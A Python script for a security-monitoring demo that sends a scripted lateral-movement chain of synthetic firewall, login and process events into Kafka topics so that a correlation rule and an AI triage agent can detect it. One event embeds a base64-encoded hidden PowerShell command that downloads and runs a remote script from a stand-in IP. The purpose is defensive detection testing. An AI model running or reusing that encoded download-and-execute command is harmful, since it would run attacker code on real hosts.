#!/usr/bin/env -S uv run --script
# /// script
# requires-python = ">=3.11"
# dependencies = ["kafka-python>=2.0"]
# ///
"""
Inject a deterministic attack chain into the three source topics.

This is the demo money-shot. The producer generators emit ambient noise;
this script fires ONE tightly-choreographed kill-chain across all three
topics that the Flink correlation rule will detect within its 10-minute
window. The Flink Agent will then triage and produce the LLM narrative.

Available scenarios:
  lateral-movement    (v1)
    1. external SSH ingress from 203.0.113.42 (RU, known-bad)
       →  soc.firewall  external_ingress signal
    2. successful privileged logon for svc_backup from that IP
       →  soc.auth      priv_auth_success signal
    3. encoded PowerShell spawned on the same host
       →  soc.endpoint  suspicious_process signal

All three land within ~10 seconds so they fall in the same HOP window.
"""

from __future__ import annotations

import argparse
import json
import sys
import time
from datetime import datetime, timezone
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent.parent / "generators"))
from _entities import (   # noqa: E402
    INTERNAL_ASSETS,
    EXTERNAL_MALICIOUS_IPS,
    THREAT_INTEL,
)

from kafka import KafkaProducer   # noqa: E402


DEFAULT_BOOTSTRAP = "localhost:9092"


def now_iso() -> str:
    return datetime.now(timezone.utc).isoformat(timespec="milliseconds").replace("+00:00", "Z")


def make_producer(bootstrap: str) -> KafkaProducer:
    return KafkaProducer(
        bootstrap_servers=bootstrap,
        value_serializer=lambda v: json.dumps(v).encode("utf-8"),
        key_serializer=lambda k: (k or "").encode("utf-8"),
        acks="all",
        linger_ms=10,
    )


def scenario_lateral_movement(producer: KafkaProducer, target_host: str,
                              target_user: str, attacker_ip_row: tuple) -> None:
    """The 3-signal lateral-movement kill chain."""
    ip, country, lat, lon, rep = attacker_ip_row
    host_ip = dict((h, i) for h, i, *_ in INTERNAL_ASSETS)[target_host]

    print(f"\n{'='*72}")
    print(f"  ATTACK INJECT — lateral-movement")
    print(f"{'='*72}")
    print(f"  attacker:  {ip} ({country}, threat={rep})")
    print(f"  target:    {target_host} ({host_ip})")
    print(f"  identity:  {target_user}")
    print(f"  scenario:  external SSH → priv logon → encoded PowerShell")
    print(f"{'='*72}\n")

    # --- Beat 1: firewall — external SSH ingress ---------------------------
    fw = {
        "event_id":  f"fw-inject-{int(time.time())}",
        "ingest_ts": now_iso(),
        "src_ip":    ip,
        "src_geo":   {"country": country, "lat": lat, "lon": lon},
        "dst_ip":    host_ip,
        "dst_port":  22,
        "protocol":  "tcp",
        "action":    "allow",
        "bytes":     8192,
        "rule_id":   "R-fw-external-ssh",
    }
    producer.send("soc.firewall", key=host_ip, value=fw)
    producer.flush(timeout=5)
    print(f"  [1/3] firewall: {ip} → {host_ip}:22 (allow)")
    time.sleep(2)

    # --- Beat 2: auth — successful privileged logon from that IP -----------
    au = {
        "event_id":     f"au-inject-{int(time.time())}",
        "ingest_ts":    now_iso(),
        "event_type":   "logon_success",
        "user":         target_user,
        "host":         target_host,
        "source_ip":    ip,
        "logon_type":   10,          # remote interactive (RDP-style)
        "is_privileged": True,
        "os_family":    "linux",
    }
    producer.send("soc.auth", key=f"{target_user}:{target_host}", value=au)
    producer.flush(timeout=5)
    print(f"  [2/3] auth:     {target_user}@{target_host} from {ip} ✓ (privileged)")
    time.sleep(3)

    # --- Beat 3: endpoint — encoded PowerShell spawned ---------------------
    ep = {
        "event_id":       f"ep-inject-{int(time.time())}",
        "ingest_ts":      now_iso(),
        "host":           target_host,
        "event_type":     "process_create",
        "process":        "powershell.exe",
        "parent_process": "sshd",
        "cmdline":        ("powershell -NoP -W Hidden -EncodedCommand "
                           "SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAYwB0ACAATgBlAHQALg"
                           "BXAGUAYgBDAGwAaQBlAG4AdAApAC4ARABvAHcAbgBsAG8AYQBk"
                           "AFMAdAByAGkAbgBnACgAJwBoAHQAdABwADoALwAvADEAOQA4A"
                           "C4ANQAxAC4AMQAwADAALgA5ADkALwB4AC4AcABzADEAJwApAA=="),
        "user":           target_user,
        "hash_sha256":    THREAT_INTEL[4][0],   # known-bad hash
    }
    producer.send("soc.endpoint", key=target_host, value=ep)
    producer.flush(timeout=5)
    print(f"  [3/3] endpoint: powershell.exe (encoded) as {target_user}@{target_host}")

    print(f"\n  ✓ chain injected. Correlation should fire within ~15 sec.")
    print(f"  → watch:  http://localhost:8501")
    print(f"  → tail:   docker exec soc-kafka /opt/kafka/bin/kafka-console-consumer.sh \\")
    print(f"                --bootstrap-server localhost:9094 --topic soc.alerts --from-beginning\n")


SCENARIOS = {
    "lateral-movement": scenario_lateral_movement,
}


def main() -> int:
    ap = argparse.ArgumentParser(description="Inject a scripted attack chain")
    ap.add_argument("--scenario", choices=list(SCENARIOS), default="lateral-movement")
    ap.add_argument("--bootstrap", default=DEFAULT_BOOTSTRAP,
                    help="Kafka bootstrap")
    ap.add_argument("--host", default="srv-web-01",
                    help="target internal host")
    ap.add_argument("--user", default="svc_backup",
                    help="identity the attacker breached")
    ap.add_argument("--attacker-ip", default=None,
                    help="external IP (must be in threat_intel for full effect)")
    args = ap.parse_args()

    # Resolve attacker IP row
    if args.attacker_ip:
        row = next((r for r in EXTERNAL_MALICIOUS_IPS if r[0] == args.attacker_ip),
                   (args.attacker_ip, "??", 0.0, 0.0, "unknown"))
    else:
        row = EXTERNAL_MALICIOUS_IPS[0]

    producer = make_producer(args.bootstrap)
    SCENARIOS[args.scenario](producer, args.host, args.user, row)
    producer.close(timeout=5)
    return 0


if __name__ == "__main__":
    sys.exit(main())
